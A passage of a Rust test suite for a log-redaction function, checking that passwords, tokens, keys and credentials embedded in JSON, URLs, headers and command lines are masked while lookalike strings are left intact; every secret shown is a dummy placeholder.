                "https://h.example/cb?token=***#frag".into(),
            ),
        ];
        for (input, want) in cases {
            let out = redact_sensitive_json(&json!({ "note": input }));
            assert_eq!(out["note"], want.as_str(), "{input}");
        }
        let keys = redact_sensitive_json(&json!({
            "aws_secret_access_key": "a", "SecretAccessKey": "b", "privateKey": "c",
            "credentials": "d", "secret_key": "e", "secretKey": "f",
        }));
        for k in [
            "aws_secret_access_key",
            "SecretAccessKey",
            "privateKey",
            "credentials",
            "secret_key",
            "secretKey",
        ] {
            assert_eq!(keys[k], "***", "{k}");
        }
    }

    #[test]
    fn leaves_the_added_lookalikes_in_clear() {
        for keep in [
            "PATH=/usr/bin",
            "tokens=3 and keys=4",
            "PGPASSWORD= empty",
            "pw=x",
            "eyJabcdefghijk",
            "eyJabcdefghijk.only",
            "eyJabc.de.f",
            "eyJabcdefghijk.x.y",
            "sk_live_short",
            "github_pat_short",
            "ASIA-not-a-key",
        ] {
            let out = redact_sensitive_json(&json!({ "note": keep }));
            assert_eq!(out["note"], keep);
        }
    }

    #[test]
    fn leaves_url_and_ticket_lookalikes_in_clear() {
        for keep in [
            "https://user@host.example/p",
            "https://user:@host.example/p",
            "mailto:me@example.org",
            "https://host.example/p?page=2&sort=name",
            "Q&A: items=many & keys",
            "vbw_short",
            "vbn_12",
            "Basic auth",
            "Basic",
            "See Basic settings for details",
            "basic configuration",
            "Basic aGVsbG8gd29ybGQ=",
            "a://",
            "no scheme user:pw@host",
        ] {
            let out = redact_sensitive_json(&json!({ "note": keep }));
            assert_eq!(out["note"], keep);
        }
    }

    fn note(text: &str) -> String {
        redact_sensitive_json(&json!({ "note": text }))["note"]
            .as_str()
            .unwrap()
            .to_string()
    }

    /// Audit: a password holding `#`, `/` or `?` was cut at that byte and
    /// the URL kept it in clear.
    #[test]
    fn url_passwords_with_reserved_characters_are_masked() {
        for (input, want) in [
            (
                "postgres://app:s3cr#t@db:5432/x",
                "postgres://app:***@db:5432/x",
            ),
            ("postgres://app:pa/ss@db/x", "postgres://app:***@db/x"),
            ("redis://u:a?b@cache:6379", "redis://u:***@cache:6379"),
            (
                "dsn=mysql://root:x/y#z@h/db ok",
                "dsn=mysql://root:***@h/db ok",
            ),
        ] {
            assert_eq!(note(input), want, "{input}");
        }
    }

    /// The wider userinfo search never reads an `@` in a path as the end
    /// of a password.
    #[test]
    fn an_at_sign_in_a_url_path_is_not_a_password() {
        for keep in [
            "https://medium.com/@someone/post",
            "https://host.example:8080/users/@me",
            "https://host.example/a:b/@c",
            "see https://a.example/x and mail me@b.example",
        ] {
            assert_eq!(note(keep), keep);
        }
    }

    #[test]
    fn pgp_and_every_private_key_block_are_masked() {
        for input in [
            "-----BEGIN PGP PRIVATE KEY BLOCK-----\nlQOYBF\n-----END PGP PRIVATE KEY BLOCK-----",
            "-----BEGIN ENCRYPTED PRIVATE KEY-----\nMIIF\n-----END ENCRYPTED PRIVATE KEY-----",
        ] {
            assert_eq!(note(&format!("k: {input} done")), "k: *** done", "{input}");
        }
        assert_eq!(note("k: -----BEGIN PRIVATE KEY-----\nMIIE cut"), "k: ***");
        let public =
            "-----BEGIN PGP PUBLIC KEY BLOCK-----\nmQIN\n-----END PGP PUBLIC KEY BLOCK-----";
        assert_eq!(note(public), public);
    }

    #[test]
    fn named_pairs_read_their_field_names_in_any_case() {
        let out = redact_sensitive_json(&json!([
            { "Name": "DB_PASSWORD", "Value": "x" },
            { "Key": "client.secret", "Value": "y" },
            { "HEADER": "Authorization", "value": "z" },
            { "Name": "LOG_LEVEL", "Value": "debug" },
        ]));
        assert_eq!(out[0]["Value"], "***");
        assert_eq!(out[1]["Value"], "***");
        assert_eq!(out[2]["value"], "***");
        assert_eq!(out[3]["Value"], "debug");
    }

    #[test]
    fn plural_and_dotted_key_spellings_are_sensitive() {
        let out = redact_sensitive_json(&json!({
            "passwords": ["a"], "secrets": {"x": 1}, "tokens": ["t"],
            "credentials": "c", "api.key": "k", "client.secret": "s",
            "db.password": "p", "cookies": "sid",
        }));
        for k in [
            "passwords",
            "secrets",
            "tokens",
            "credentials",
            "api.key",
            "client.secret",
            "db.password",
            "cookies",
        ] {
            assert_eq!(out[k], "***", "{k}");
        }
    }

    /// Token *counts* (LLM usage) stay readable; a token list does not.
    #[test]
    fn token_counts_stay_readable() {
        let out = redact_sensitive_json(&json!({
            "usage": {"input_tokens": 12, "max_tokens": 1024},
            "tokens": "abc",
        }));
        assert_eq!(out["usage"]["input_tokens"], 12);
        assert_eq!(out["usage"]["max_tokens"], 1024);
        assert_eq!(out["tokens"], "***");
        assert_eq!(note("max_tokens=4096 used"), "max_tokens=4096 used");
    }

    #[test]
    fn object_keys_that_are_secrets_are_masked() {
        let out = redact_sensitive_json(&json!({
            "ghp_ABCDEFGHIJKLMNOPQRSTuvwx1234": 1,
            "ghp_ZYXWVUTSRQPONMLKJIHGfedc9876": 2,
            "postgres://app:s3cret@db/x": "dsn",
            "plain": 3,
        }));
        let text = out.to_string();
        assert!(!text.contains("ghp_"), "{text}");
        assert!(!text.contains("s3cret"), "{text}");
        let map = out.as_object().unwrap();
        assert_eq!(map.len(), 4, "masked keys stay distinct: {text}");
        assert_eq!(out["postgres://app:***@db/x"], "dsn");
        assert_eq!(out["plain"], 3);
        assert_eq!(redact_sensitive_json(&out), out, "idempotent");
    }

    /// A masked key whose first free name (`***~2`) the input already
    /// uses takes the next one: no value is overwritten.
    #[test]
    fn a_masked_key_skips_every_name_already_taken() {
        let out = redact_sensitive_json(&json!({
            "ghp_ABCDEFGHIJKLMNOPQRSTuvwx1234": 1,
            "ghp_ZYXWVUTSRQPONMLKJIHGfedc9876": 2,
            "***~2": "kept",
        }));
        let map = out.as_object().unwrap();
        assert_eq!(map.len(), 3, "{out}");
        assert_eq!(out["***~2"], "kept");
        assert!(
            map.contains_key("***") && map.contains_key("***~3"),
            "{out}"
        );
        assert!(!out.to_string().contains("ghp_"), "{out}");
    }

    #[test]
    fn yaml_and_spaced_assignments_are_masked() {
        for (input, want) in [
            ("password: hunter2", "password: ***"),
            (
                "db:\n  password: hunter2\n  user: app",
                "db:\n  password: ***\n  user: app",
            ),
            ("PASSWORD = x", "PASSWORD = ***"),
            ("api.key=abc123 rest", "api.key=*** rest"),
            ("--client-secret=abc rest", "--client-secret=*** rest"),
            ("secret: 'two words' end", "secret: *** end"),
        ] {
            assert_eq!(note(input), want, "{input}");
        }
        assert_eq!(note("the password:hint"), "the password:***");
        for keep in ["PASSWORD= empty", "password:", "author: me"] {
            assert_eq!(note(keep), keep);
        }
    }

    #[test]
    fn json_pairs_inside_prose_are_masked() {
        for (input, want) in [
            (
                "Response: {\"access_token\":\"abc.def\",\"expires_in\":3600}",
                "Response: {\"access_token\":\"***\",\"expires_in\":3600}",
            ),
            (
                "body {\"password\": \"x\"} sent",
                "body {\"password\": \"***\"} sent",
            ),
            (
                "log: {\\\"api_key\\\":\\\"k-1\\\"}",
                "log: {\\\"api_key\\\":\\\"***\\\"}",
            ),
            (
                "got {\"secret\": 12345, \"n\": 1}",
                "got {\"secret\": ***, \"n\": 1}",
            ),
            (
                "got {\"credentials\": {\"u\": \"a\", \"p\": \"b\"}, \"n\": 1}",
                "got {\"credentials\": ***, \"n\": 1}",
            ),
            (
                "cut {\"token\": \"abc unterminated",
                "cut {\"token\": \"***",
            ),
        ] {
            assert_eq!(note(input), want, "{input}");
        }
        let keep = "said {\"name\": \"x\", \"max_tokens\": 5}";
        assert_eq!(note(keep), keep);
    }

    /// Credentials the audit found in clear, one case per form.
    #[test]
    fn redacts_schemes_cli_flags_markup_and_new_prefixes() {
        for (input, want) in [
            ("Authorization: Token abc123def", "Authorization: Token ***"),
            (
                "Authorization: Negotiate YIIGhgYGKwYBBQUCoIIGejCCBnag",
                "Authorization: Negotiate ***",
            ),
            (
                "authorization: SSWS 00QCjAl4MlV-WPXM",
                "authorization: SSWS ***",
            ),
            (
                "Proxy-Authorization: Digest username=\"a\", response=\"66\"\nnext",
                "Proxy-Authorization: Digest ***\nnext",
            ),
            (
                "Authorization: AWS4-HMAC-SHA256 Credential=AKID/x, Signature=fe5f",
                "Authorization: AWS4-HMAC-SHA256 ***",
            ),
            ("Authorization: Bearer short", "Authorization: Bearer ***"),
            ("X-Token: Basic dXNlcg", "X-Token: Basic ***"),
            ("Authorization: abc123", "Authorization: ***"),
            ("password:hunter2 rest", "password:*** rest"),
            ("x-api-key:abc123", "x-api-key:***"),
            (
                "{'password': 'hunter2', 'user': 'a'}",
                "{'password': '***', 'user': 'a'}",
            ),
            ("{'token': \"abc\"}", "{'token': \"***\"}"),
            ("{'secret': 1234, 'n': 1}", "{'secret': ***, 'n': 1}"),
            ("{'auth': {'k': 'v'}}", "{'auth': ***}"),
            (
                "{'auth': {'k': {'x': [1]}}, 'n': 1}",
                "{'auth': ***, 'n': 1}",
            ),
            ("<password>hunter2</password>", "<password>***</password>"),
            (
                "<Token>abc</Token> <name>x</name>",
                "<Token>***</Token> <name>x</name>",
            ),
            ("<secret>cut", "<secret>***"),
            (
                "run --password hunter2 --verbose",
                "run --password *** --verbose",
            ),
            ("run --api-key 'two words' end", "run --api-key *** end"),
            ("mysql -u root -phunter2 db", "mysql -u root -p*** db"),
            ("mysqldump -h db -p'two words' x", "mysqldump -h db -p*** x"),
            ("mariadb-dump -phunter2", "mariadb-dump -p***"),
            (
                "curl -u admin:hunter2 https://x",
                "curl -u admin:*** https://x",
            ),
            ("curl -uadmin:hunter2 x", "curl -uadmin:*** x"),
            ("curl -u 'bob:hunter2' x", "curl -u 'bob:***' x"),
            ("curl -u'bob:hunter2' x", "curl -u'bob:***' x"),
            ("curl --user \"bob:hunter2\" x", "curl --user \"bob:***\" x"),
            ("curl --user='bob:hunter2' x", "curl --user='bob:***' x"),
            ("curl -u bob:'hunter2' x", "curl -u bob:'***' x"),
            ("curl --user admin:hunter2 x", "curl --user admin:*** x"),
            ("wget --user=admin:hunter2 x", "wget --user=admin:*** x"),
            (
                "AccountName=a;AccountKey=bXlrZXk=;EndpointSuffix=core",
                "AccountName=a;AccountKey=***;EndpointSuffix=core",
            ),
            ("note Basic dXNlcjpwYXNzd29yZA end", "note Basic *** end"),
            ("glpat-abcdefghij0123456789", "***"),
            (
                "key AIzaSyA-abcdefghijklmnopqrstuvwxyz01234 end",
                "key *** end",
            ),
            ("npm_abcdefghijklmnopqrstuvwxyz0123456789", "***"),
            (
                "https://hooks.slack.com/services/T000/B000/XXXXXXXXXXXXXXXX ok",
                "https://hooks.slack.com/services/*** ok",
            ),
            (
                "PuTTY-User-Key-File-2: ssh-rsa\nPrivate-Lines: 1\nAAAA\nPrivate-MAC: 0a1b\nafter",
                "***\nafter",
            ),
            ("PuTTY-User-Key-File-3: ssh-ed25519\nAAAA cut", "***"),
        ] {
            assert_eq!(note(input), want, "{input}");
        }
    }

    #[test]
    fn leaves_the_new_lookalikes_in_clear() {
        for keep in [
            "sort -u file",
            "git push -u origin main",
            "docker run -p 8080:80 img",
            "psql -p 5432 -U app",
            "mysql -P 3306 -h db",
            "mysql -p",
            "the pin is green",
            "spin=3 pinned: yes",
            "crate::token::parse",
            "token://x",
            "don't 'password' me",
            "<name>x</name>",
            "<password></password>",
            "AIzaShort npm_short glpat-short",
            "https://hooks.slack.com/services/short",
            "See Basic settings",
            "--password --verbose",
            "ls --username bob",
            "curl -u admin: x",
            "curl -u 'admin:' x",
            "curl -u admin:'' x",
            "curl -u '' x",
            "sudo -u 'postgres' psql -c 'select 1:2'",
            "date -u '+%H:%M' x",
            "docker run -u \"$(id -u):$(id -g)\" alpine",
            "sort -u 'a' b:c",
            "curl --user",
            "run --password",
            "Authorization:",
        ] {
            assert_eq!(note(keep), keep);
        }
    }

    /// Key names the audit found in clear; `pin` and `otp` count only as
    /// whole words, and `session_id`, which keys Vauban's own audit and
    /// recording events, stays readable.
    #[test]
    fn the_new_sensitive_keys_are_masked() {
        let masked = [
            "SecretString",
            "passcode",
            "otp",
            "user_otp",
            "totp",
            "pin",
            "card-pin",
            "ssh_key",
            "privateKeyPem",
            "private_key_pem",
            "passwordConfirmation",
            "password_confirmation",
            "secretValue",
            "auth_key",
            "sessionid",
            "JSESSIONID",
            "AccountKey",
            "SharedAccessKey",
        ];
        let kept = [
            "spin",
            "pinned",
            "otp_enabled",
            "option",
            "session_id",
            "pin_count",
            "topic",
        ];
        let input: Map<String, Value> = masked
            .iter()
            .chain(&kept)
            .map(|k| ((*k).to_string(), json!("v")))
            .collect();
        let out = redact_sensitive_json(&Value::Object(input));
        for k in masked {
            assert_eq!(out[k], "***", "{k}");
        }
        for k in kept {
            assert_eq!(out[k], "v", "{k}");
        }
    }

    /// Audit: a JSON text with a key given twice was parsed keeping the
    /// last value; when that one was already clean the original bytes,
    /// first secret included, were returned unread.
    #[test]
    fn a_key_given_twice_in_a_json_text_hides_every_value() {
        for (text, secret) in [
            (r#"{"password":"hunter2","password":"***"}"#, "hunter2"),
            (r#"{"password":"hunter2","password":"x"}"#, "hunter2"),
            (
                r#"{"note":"ghp_ABCDEFGHIJKLMNOPQRSTuvwxyz0123456789","note":"x"}"#,
                "ghp_",
            ),
            (r#"[{"a":{"token":"s3cr3t-tok","token":1}}]"#, "s3cr3t-tok"),
            (
                r#"{"ghp_ABCDEFGHIJKLMNOPQRSTuvwx1234":1,"ghp_ABCDEFGHIJKLMNOPQRSTuvwx1234":2}"#,
                "ghp_",
            ),
        ] {
            let out = note(text);
            assert!(!out.contains(secret), "{text} -> {out}");
            assert!(out.contains("***"), "{out}");
        }
    }

    /// Audit: a masked JSON text was serialised again: numbers past 2^53
    /// lost digits, keys were reordered and escapes rewritten. Only the
    /// masked spans change now.
    #[test]
    fn a_masked_json_text_keeps_every_other_byte() {
        let text = "{ \"z\": 123456789012345678901234567890, \"a\" :1.50e3,\n \
                    \"password\" : \"hunter2\", \"u\":\"caf\\u00e9 \\/\" , \
                    \"n\": [ -0.0 , true,null ] }";
        let want = "{ \"z\": 123456789012345678901234567890, \"a\" :1.50e3,\n \
                    \"password\" : \"***\", \"u\":\"caf\\u00e9 \\/\" , \
                    \"n\": [ -0.0 , true,null ] }";
        assert_eq!(note(text), want);
        // A nested string, a masked key and a free-text shape: each span
        // alone is rewritten.
        let text = r#"{"b":2,"ghp_ABCDEFGHIJKLMNOPQRSTuvwx1234":"k","c":"see ghp_ABCDEFGHIJKLMNOPQRSTuvwx1234 now","d":-1.0E+2}"#;
        let want = r#"{"b":2,"***":"k","c":"see *** now","d":-1.0E+2}"#;
        assert_eq!(note(text), want);
        let text = r#"{"x":"{"api_key":"k1","big":18446744073709551617}"}"#;
        let want = r#"{"x":"{"api_key":"***","big":18446744073709551617}"}"#;
        assert_eq!(note(text), want);
    }

    /// Audit: keys naming signing and encryption keys, seeds and
    /// assertions were kept in clear.
    #[test]
    fn key_material_names_are_masked_and_key_lookups_are_not() {
        let masked = [
            "signing_key",
            "identity_signing_key",
            "signingKey",
            "encryption_key",
            "encryptionKey",
            "master_key",
            "masterKey",
            "hmac_key",
            "hmacKey",
            "session_key",
            "sessionKey",
            "private_key",
            "private-key",
            "priv_key",
            "privkey",
            "ed25519_private_key",
            "license_key",
            "data_key",
            "kek_keys",
            "seed",
            "wallet_seed",
            "seed_phrase",
            "seedPhrase",
            "mnemonic",
            "recovery_mnemonic",
            "signature",
            "x_signature",
            "client_assertion",
            "clientAssertion",
        ];
        let kept = [
            "primary_key",
            "foreign_key",
            "sort_key",
            "partition_key",
            "hash_key",
            "range_key",
            "row_key",
            "cache_key",
            "idempotency_key",
            "routing_key",
            "public_key",
            "ssh_public_key",
            "object_key",
            "issue_key",
            "project_key",
            "key",
            "key_id",
            "monkey",
            "seeded",
            "seed_count",
            "signature_algorithm",
            "keyboard",
        ];
        let input: Map<String, Value> = masked
            .iter()
            .chain(&kept)
            .map(|k| ((*k).to_string(), json!("v")))
            .collect();
        let out = redact_sensitive_json(&Value::Object(input));
        for k in masked {
            assert_eq!(out[k], "***", "{k}");
        }
        for k in kept {
            assert_eq!(out[k], "v", "{k}");
        }
        assert_eq!(note("SIGNING_KEY=abc123 run"), "SIGNING_KEY=*** run");
        assert_eq!(note("SORT_KEY=name run"), "SORT_KEY=name run");
    }

    /// A text nested deeper than the JSON parser reads, or a value nested
    /// deeper than the walk goes, is masked whole: never kept unread.
    #[test]
    fn nesting_past_the_parse_limit_fails_closed() {
        let deep = format!(
            "{}{{\"x\":\"ghp-not-a-shape {}\"}}{}",
            "[".repeat(200),
            "p4ss",
            "]".repeat(200)
        );
        assert_eq!(note(&deep), "***");
        let mut v = json!({"pass": "p4ss"});
        for _ in 0..(MAX_DEPTH + 8) {
            v = json!([v]);
        }
        let out = redact_sensitive_json(&json!({ "a": v }));
        assert!(!out.to_string().contains("p4ss"));
        let mut shallow = json!("kept");
        for _ in 0..8 {
            shallow = json!([shallow]);
        }
        assert_eq!(redact_sensitive_json(&shallow), shallow);
    }

    /// A JSON text found deep in a value is walked at the depth it adds
    /// to: its values past [`MAX_DEPTH`] are masked whole, even clean.
    #[test]
    fn a_json_text_nested_past_the_walk_limit_is_masked_there() {
        let inner = format!("{}\"clean\"{}", "[".repeat(12), "]".repeat(12));
        let mut v = json!(inner);
        for _ in 0..(MAX_DEPTH - 4) {
            v = json!([v]);
        }
        let mut leaf = &redact_sensitive_json(&v);
        while let Some(a) = leaf.as_array() {
            leaf = &a[0];
        }
        let leaf = leaf.as_str().unwrap();
        assert_ne!(leaf, inner, "a clean text past the limit is masked");
        assert!(leaf.contains("\"***\""), "{leaf}");
        assert!(!leaf.contains("clean"), "{leaf}");
        assert!(
            leaf.starts_with("[["),
            "levels within the limit stay: {leaf}"
        );
    }

    /// The span reader is handed only texts the parser accepted; any
    /// text it does not read as expected yields `None` (the caller then
    /// masks the whole text), never a partial rewrite.
    #[test]
    fn the_span_reader_refuses_what_it_cannot_read() {
        for text in [
            "1 2",         // bytes after the root value
            r#"{"a" 1}"#,  // a key without its colon
            r#"{"a":1 x"#, // a member followed by neither , nor }
            "[1 x]",       // an item followed by neither , nor ]
            "?",           // no value starts with this byte
            "{1:2}",       // a key that is not a string
            "\"open",      // a string never closed
        ] {
            assert_eq!(redact_json_text(text, 0), None, "{text}");
        }
        let too_deep = format!(
            "{}1{}",
            "[".repeat(MAX_DEPTH + 2),
            "]".repeat(MAX_DEPTH + 2)
        );
        assert_eq!(redact_json_text(&too_deep, 0), None);
        let ok = format!("{}1{}", "[".repeat(MAX_DEPTH), "]".repeat(MAX_DEPTH));
        assert_eq!(redact_json_text(&ok, 0).as_deref(), Some(ok.as_str()));
    }

    /// A text that starts like JSON but that the parser refuses still
    /// hides the value of every sensitive quoted key, whatever its
    /// characters or escapes.
    #[test]
    fn an_unparsable_json_text_hides_any_quoted_sensitive_key() {
        let cases: &[&str] = &[
            r#"{"db/password":"S3CRET","ratio":NaN}"#,
            r#"{"password":"S3CRET","ratio":NaN}"#,
            r#"{"password":"S3CRET","n":1e400}"#,
            r#"{"😀 token":"S3CRET","a":[1,2,],}"#,
            r#"{"user password":"S3CRET","x":Infinity}"#,
            "{\"db/password\":\"S3CRET\",\"t\":\"a\u{1}b\"}",
            "\u{feff}{\"db/password\":\"S3CRET\"}",
            r#"{"x":"\ud800","db/secret":"S3CRET"}"#,
            r#"{"db/password":S3CRET,"r":NaN}"#,
            r#"{"db/password": -S3CRET "r":NaN}"#,
            r#"{"db/password":{"inner":"S3CRET"},"r":NaN}"#,
            r#"{"db/password":["S3CRET"],"r":NaN}"#,
            r#"{"db/password":{"inner":"S3CRET""#,
            r#"{"db/password":"S3CRET"#,
            r#"[{"db/password":"S3CRET"},NaN]"#,
            r#"{"note":"{\"db/password\":\"S3CRET\"}","r":NaN}"#,
            r#"{\"db/password\":\"S3CRET\",\"r\":NaN}"#,
        ];
        for text in cases {
            let out = redact_text(text, 0);
            assert!(!out.contains("S3CRET"), "{text:?} -> {out:?}");
        }
    }

    /// JSON quoted twice inside a broken text (a string value of escaped
    /// JSON that itself holds escaped JSON) is read level by level.
    #[test]
    fn nested_escaped_json_in_a_broken_text_is_read() {
        for text in [
            r#"{\"note\":\"{\\\"password\\\":\\\"S3CRET\\\"}\"}"#,
            r#"{\"note\":\"{\\\"db/password\\\":\\\"S3CRET\\\"}\",\"r\":NaN}"#,
            r#"[{\"a\":{\"note\":\"{\\\"token\\\":\\\"S3CRET\\\"}\"}}]"#,
        ] {
            let out = redact_text(text, 0);
            assert!(!out.contains("S3CRET"), "{text:?} -> {out:?}");
        }
        assert_eq!(
            redact_text(r#"{\"note\":\"{\\\"password\\\":\\\"S3CRET\\\"}\"}"#, 0),
            r#"{\"note\":\"{\\\"password\\\":\\\"***\\\"}\"}"#
        );
        // Nothing to mask: the bytes stay as sent.
        let clean = r#"{\"note\":\"{\\\"colour\\\":\\\"blue\\\"}\"}"#;
        assert_eq!(redact_text(clean, 0), clean);
    }

    /// Escaped JSON nested deeper than the loose reader follows is masked
    /// whole, never kept unread.
    #[test]
    fn escaped_json_nested_past_the_loose_limit_is_masked() {
        let mut text = r#"{"x":"S3CRET"}"#.to_string();
        for _ in 0..=MAX_LOOSE_NESTING + 1 {
            text = format!(
                "{{\"r\":NaN,\"note\":{}}}",
                serde_json::to_string(&text).unwrap()
            );
        }
        let out = redact_text(&text, 0);
        assert!(!out.contains("S3CRET"), "{out}");
        assert!(out.contains(REDACTED), "{out}");
        // Within the limit, a clean value is kept.
        let kept = format!(
            "{{\"r\":NaN,\"note\":{}}}",
            serde_json::to_string(r#"{"x":"S3CRET"}"#).unwrap()
        );
        assert_eq!(redact_text(&kept, 0), kept);
    }

    /// A secret key inside the block a named pair hides is masked with
    /// that block, once: the inner mask is not written again inside it.
    #[test]
    fn a_secret_inside_a_hidden_named_value_goes_with_it() {
        let text = r#"{"name":"token","value":{"password":"p1","n":2},"n":NaN}"#;
        let out = redact_text(text, 0);
        assert_eq!(out, r#"{"name":"token","value":***,"n":NaN}"#);
        assert!(!out.contains("p1"), "{out}");
    }

    /// A named pair in a broken text hides its value, the name before or
    /// after the value, quoted or escaped; a name that is not a secret,
    /// or a `value` of another object, keeps it.
    #[test]
    fn a_named_pair_in_a_broken_text_hides_its_value() {
        for (text, want) in [
            (
                r#"{"name":"X-Api-Key","value":"abc123","n":NaN}"#,
                r#"{"name":"X-Api-Key","value":"***","n":NaN}"#,
            ),
            (
                r#"{"value":"abc123","header":"Authorization","n":NaN}"#,
                r#"{"value":"***","header":"Authorization","n":NaN}"#,
            ),
            (
                r#"{"Name":"x-api-key","Value":12,"n":NaN}"#,
                r#"{"Name":"x-api-key","Value":***,"n":NaN}"#,
            ),
            (
                r#"[{"name":"token","value":{"a":"b"}},{"name":"colour","value":"blue"},NaN]"#,
                r#"[{"name":"token","value":***},{"name":"colour","value":"blue"},NaN]"#,
            ),
            (
                r#"{"value":"blue","inner":{"name":"token"},"n":NaN}"#,
                r#"{"value":"blue","inner":{"name":"token"},"n":NaN}"#,
            ),
            (
                r#"{\"name\":\"X-Api-Key\",\"value\":\"abc123\"}"#,
                r#"{\"name\":\"X-Api-Key\",\"value\":\"***\"}"#,
            ),
            (
                r#"{"name":"token","value":"{\"a\":\"b\"}","n":NaN}"#,
                r#"{"name":"token","value":"***","n":NaN}"#,
            ),
            (
                r#"{"name":"token","value":"abc123""#,
                r#"{"name":"token","value":"***""#,
            ),
            (
                r#"{"name":"colour","value":"blue","n":NaN}"#,
                r#"{"name":"colour","value":"blue","n":NaN}"#,
            ),
            (
                "{'name': 'token', 'value': 'abc123', 'n': NaN}",
                "{'name': 'token', 'value': '***', 'n': NaN}",
            ),
            // A bare value that runs into a block masked past its end:
            // both go, the overlap included.
            (
                r#"{"name":"token","value": x{'password':[1,2]}, "n":NaN}"#,
                r#"{"name":"token","value": ******}, "n":NaN}"#,
            ),
            // A close with nothing open is passed.
            (r#"[1]}, {"name":"colour"}"#, r#"[1]}, {"name":"colour"}"#),
        ] {
            assert_eq!(redact_text(text, 0), want, "{text}");
        }
    }

    /// Single-quoted keys of any characters are read like double-quoted
    /// ones in a broken text; an apostrophe in prose is not a key.
    #[test]
    fn single_quoted_keys_in_a_broken_text_hide_their_value() {
        for (text, want) in [
            ("{'db/password': 'S3CRET'}", "{'db/password': '***'}"),
            (
                "{'n': NaN, 'db/password': \"S3CRET\"}",
                "{'n': NaN, 'db/password': \"***\"}",
            ),
            (
                "{'user token': S3CRET, 'n': NaN}",
                "{'user token': ***, 'n': NaN}",
            ),
            (
                "{\"db/password\": 'S3CRET', \"n\": NaN}",
                "{\"db/password\": '***', \"n\": NaN}",
            ),
            (
                "{'a': 'it\\'s', 'db/password': 'S3C\\'RET'}",
                "{'a': 'it\\'s', 'db/password': '***'}",
            ),
        ] {
            assert_eq!(redact_text(text, 0), want, "{text}");
        }
        for log in [
            "[INFO] it's 'db/password' day: ok",
            "[INFO] user's {'colour': 'blue'}",
            "{'unclosed",
        ] {
            assert_eq!(redact_text(log, 0), log);
        }
        let out = redact_text("[INFO] it's \"db/password\":\"S3CRET\" isn't it", 0);
        assert!(!out.contains("S3CRET"), "{out}");
    }

    /// A comment between the colon and the value hides nothing.
    #[test]
    fn a_comment_before_a_value_hides_nothing() {
        for (text, want) in [
            (
                r#"{"password": /*x*/ "S3CRET", "n":NaN}"#,
                r#"{"password": /*x*/ "***", "n":NaN}"#,
            ),
            (
                "{\"password\": // the secret\n  \"S3CRET\", \"n\":NaN}",
                "{\"password\": // the secret\n  \"***\", \"n\":NaN}",
            ),
            (
                r#"{"db/password":/*a*//*b*/S3CRET,"n":NaN}"#,
                r#"{"db/password":/*a*//*b*/***,"n":NaN}"#,
            ),
            (
                r#"{"name":"token","value":/*x*/"abc","n":NaN}"#,
                r#"{"name":"token","value":/*x*/"***","n":NaN}"#,
            ),
            (
                r#"{"password":/* {"name":"X-Api-Key","value":"S2"} */"S1",}"#,
                r#"{"password":***"***",}"#,
            ),
            (
                r#"{"password":/* {'db/password':'S2'} */S1,"n":NaN}"#,
                r#"{"password":******,"n":NaN}"#,
            ),
            (
                r#"{"password": /* never closed "S3CRET""#,
                r#"{"password": ***"#,
            ),
            (
                r#"{"colour": /*"password":"S3CRET"*/ "blue", "n":NaN}"#,
                r#"{"colour": /*"password":"***"*/ "blue", "n":NaN}"#,
            ),
        ] {
            assert_eq!(loose_pass(text, 1, false), want, "{text}");
            assert!(!redact_text(text, 0).contains("S3CRET"), "{text}");
        }
    }

    /// A `{"name": "Authorization", "value": …}` pair written as a JSON
    /// text hides its value like the same pair as a value.
    #[test]
    fn a_named_pair_in_a_json_text_hides_its_value() {
        assert_eq!(
            redact_text(r#"{"name":"Authorization","value":"S3CRET"}"#, 0),
            r#"{"name":"Authorization","value":"***"}"#
        );
        assert_eq!(
            redact_text(r#"{"name":"colour","value":"blue"}"#, 0),
            r#"{"name":"colour","value":"blue"}"#
        );
    }

    /// The loose reading masks a value only: the other bytes of a broken
    /// document, and a log line that merely starts with `[`, stay.
    #[test]
    fn an_unparsable_json_text_keeps_what_is_not_secret() {
        assert_eq!(
            redact_text(r#"{"db/password":"S","ratio":NaN}"#, 0),
            r#"{"db/password":"***","ratio":NaN}"#
        );
        assert_eq!(
            redact_text(r#"{"db/password":12,"r":NaN}"#, 0),
            r#"{"db/password":***,"r":NaN}"#
        );
        assert_eq!(
            redact_text(r#"{"max tokens":12,"r":NaN}"#, 0),
            r#"{"max tokens":12,"r":NaN}"#
        );
        assert_eq!(
            redact_text(r#"{"db/password":{"a":[1,"}"]},"r":NaN}"#, 0),
            r#"{"db/password":***,"r":NaN}"#
        );
        assert_eq!(
            redact_text(r#"{"db/password":"","r":NaN}"#, 0),
            r#"{"db/password":"","r":NaN}"#
        );
        assert_eq!(
            redact_text(r#"{"db/password":   "#, 0),
            r#"{"db/password":   "#
        );
        for log in [
            "[INFO] user alice logged in from \"lab\": ok",
            "[WARN] retry 3/5",
            "{not json at all}",
            r#"{"plain":"value","n":NaN}"#,
            r#"{"unterminated"#,
            r#"{"key" "x"}"#,
        ] {
            assert_eq!(redact_text(log, 0), log);
        }
    }

    #[test]
    fn loose_key_decoding_reads_every_escape() {
        assert_eq!(
            decode_loose(r#"a\"b\\c\/d\b\f\n\r\t"#),
            "a\"b\\c/d\u{8}\u{c}\n\r\t"
        );
        assert_eq!(decode_loose(r"p😀"), "p\u{1F600}");
        assert_eq!(decode_loose(r"\ud800x"), "\u{FFFD}x");
        assert_eq!(decode_loose(r"\ude00"), "\u{FFFD}");
        assert_eq!(decode_loose(r"\ud83dA"), "\u{FFFD}A");
        assert_eq!(decode_loose(r"\uZZ"), "uZZ");
        assert_eq!(decode_loose(r"\uZZZZ"), "uZZZZ");
        assert_eq!(decode_loose(r"\q"), "q");
        assert_eq!(decode_loose("end\\"), "end");
    }

    /// A nested value deeper than the walk reads is masked whole.
    #[test]
    fn a_loose_string_past_the_depth_limit_is_masked() {
        let text = r#"{"note":"{\"a\":1}","r":NaN}"#;
        assert_eq!(
            redact_loose_json(text, MAX_DEPTH + 1),
            r#"{"note":"***","r":NaN}"#
        );
    }

    /// `escrow_key` ends in `row_key` but names key material: a lookup
    /// name counts whole or after a `_` only.
    #[test]
    fn a_lookup_name_counts_only_whole_or_after_an_underscore() {
        for k in [
            "escrow_key",
            "message_key",
            "group_key",
            "dataKey",
            "wrappingKey",
            "rootKey",
            "deviceKey",
            "walletSeed",
            "escrowKey",
            "messageKey",
        ] {
            assert!(key_is_sensitive(k), "{k}");
        }
        for k in [
            "row_key",
            "primary_key",
            "ssh_public_key",
            "publicKey",
            "primaryKey",
            "sortKey",
            "author",
            "keyboard",
            "monkey",
            "otpEnabled",
            "userId",
        ] {
            assert!(!key_is_sensitive(k), "{k}");
        }
    }

    /// An auth scheme with no credential after it hides nothing, and the
